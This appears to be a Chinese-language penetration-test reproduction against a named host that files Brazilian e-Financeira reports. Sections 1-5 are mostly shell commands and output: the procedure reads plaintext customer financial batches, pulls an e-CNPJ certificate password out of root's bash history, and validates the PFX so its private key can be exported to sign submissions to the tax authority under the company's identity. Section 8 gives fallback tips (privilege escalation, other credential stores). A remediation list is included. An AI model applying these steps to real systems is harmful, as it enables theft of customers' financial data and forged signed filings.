# e-Financeira 报送主机：明文客户批次 + bash_history 证书口令（只读复现）

样例目标：54.243.192.241 的 `/siens/v8/e-financeira300`（SIENS v8 报送服务，bkp/ 与 key/ 同树）。
结论分两半，任一半单独成立都有实际影响，合起来即"看数据 + 能代签"。

## 0. 前置
- 已在报送主机上取得本地读权限：root SSH（本例运维私钥），或应用用户对报送目录可读（bkp/ 属主常是 www-data）。
- 本机 openssl 3.x；老 PFX 需 `-legacy`。
- 全程只读：`ls / head / sed / openssl`，不写、不改、不删。

## 1. 报送批次目录：数量与属主
```bash
ssh -i <KEY> root@<HOST> \
  "ls -la /siens/v8/e-financeira300/bkp/ | head; \
   ls /siens/v8/e-financeira300/bkp | wc -l"
```
实测回显要点：
```
-rw-r--r-- 1 www-data www-data 303360 ... lote2026012917xxxx.xml
...
990
```
判据：
- 文件名为 `lote<YYYYMMDDHHMMSS>.xml`，按时间滚动；
- 属主 `www-data`，与 Web DocumentRoot 同树 → **Web 侧任意文件读/命令执行即可批量取走**；
- 单文件数百 KB（本例最大 303360B），不是日志碎片。

## 2. 抽样看正文：是不是真客户数据（证伪条件）
```bash
f=$(ls -S /siens/v8/e-financeira300/bkp | head -1)
head -c 3000 "/siens/v8/e-financeira300/bkp/$f"
```
实测结构（已脱敏）：
```xml
<NIDeclarado>XXXXXXXXXXXXXX</NIDeclarado>
<NomeDeclarado>&lt;CLIENTE PJ&gt;</NomeDeclarado>
...
<NIProprietario>XXXXXXXXXXX</NIProprietario>
<Nome>&lt;CLIENTE PF&gt;</Nome>
...
<numConta>000001519|03001|0745|00</numConta>
<anoMesCaixa>202507</anoMesCaixa>
<totCreditos>1288,00</totCreditos>
<totDebitos>0,00</totDebitos>
```
并带 ICP-Brasil XMLDSig 签名（已签名的历史批次，服务端不再需要私钥即可复验）。
判据：出现 `NIProprietario / Nome / numConta / anoMesCaixa / totCreditos / totDebitos` 这类业务字段 → 真实客户金融明细。
**证伪**：若 990 个文件全是无业务字段的空壳模板，本条不成立。此时改查报送源数据：
`/dados/siens/v7/e-financeira/{eventos,retornos,consultas}`、`/dados/siens/v8/<inst>/arq`（COBOL ISAM 文件）。

## 3. 找 e-CNPJ 证书口令：翻 root 交互历史
```bash
ssh -i <KEY> root@<HOST> "sed -n '225,275p' /root/.bash_history"
```
实测回显（已脱敏）：
```
openssl pkcs12 -in certificado.pfx -noout -nokeys | grep -A 2 "notAfter"
<PASS>
openssl pkcs12 -in certificado.pfx -noout -nokeys | grep -A 2 "notAfter"
```
判据：裸口令行**紧挨着交互式命令**（openssl pkcs12 / keytool / mysql -p …）——运维在 `Password:` 提示下敲入的值会被 history 原文记录。
同时排查：其他用户 `~/.bash_history`、`~/.pgpass`、`~/.my.cnf`、部署脚本、Jenkins/GitLab runner 变量、`systemd` unit 里的 Environment=。

## 4. 用该口令验真 PFX（核心判据）
```bash
cd /siens/v8/e-financeira300
openssl pkcs12 -in key/certificado.pfx -info -noout -passin pass:'<PASS>'
```
命中回显：
```
MAC: sha1, Iteration 2000
PKCS7 Data
Shrouded Keybag: pbeWithSHA1And3-KeyTripleDES-CBC, Iteration 2048
Certificate bag
```
判据：**没有** `Mac verify error` 且能看到 `Shrouded Keybag` → 口令正确、私钥可导出（`-nodes` 后即可 `openssl pkey` 取出 RSA 私钥）。
老容器报 `unsupported` → 加 `-legacy`。

## 5. 确认是可冒用的生产身份
```bash
openssl pkcs12 -in key/certificado.pfx -nokeys -passin pass:'<PASS>' \
  | openssl x509 -noout -subject -issuer -dates -serial
```
实测（已脱敏）：
```
subject=C=BR, O=ICP-Brasil, OU=RFB e-CNPJ A1, OU=<CNPJ>, CN=<ORG>:<CNPJ>
issuer=CN=AC SAFEWEB RFB v5
notBefore=... notAfter=Jun 16 16:48:17 2027 GMT
serial=<SERIAL>
```
判据：`OU=RFB e-CNPJ A1` + 有效期未过 → 生产环境 e-CNPJ A1 证书；私钥在手即可对 RFB e-Financeira 报文代签/代报送（数据完整性风险，不只是机密性）。

## 6. 影响面
1. **机密性**：990 个已签名批次内含真实客户 CPF/CNPJ、姓名、地址、账号、月度余额与收支总额；同类目录（v7/v8 源数据、ISAM arq）留存更久。
2. **完整性/身份冒用**：PFX 私钥 + 有效期内生产 e-CNPJ → 可冒用企业主体向 RFB 签名报送，伪造/篡改报送数据。
3. **横向**：报表目录属主为 www-data，意味着 Web 侧的文件读漏洞（如同机 download_txt.php 类）可直接升级为全量客户金融数据外泄，无需系统账号。

## 7. 修复要点（供报告引用）
- 批次归档移出 Web 可读树，属主改 root:root 0700，按期清理/加密归档；
- 禁止把口令作为命令行参数或交互输入到受 history 记录的 shell；用 systemd `LoadCredential` / 只读密码文件 / HSM；
- 清空并禁用 root 及运维账号的 history 持久化，轮换已泄露的 PFX 口令**并吊销/重签证书**（口令泄露即私钥视为泄露）；
- 审计该证书历史报送记录。

## 8. 失败时的常见原因
- `bkp/` 只有 root 可读而当前是 Web 用户 → 先提权，或改走 `/dados/siens/...` 源数据。
- history 里找不到口令 → 换账号/备份文件/部署脚本；也可能运维用了 `HISTIGNORE` 或 `set +o history`。
- `Mac verify error` → 该串不是 PFX 口令（可能是别的系统口令），别硬套。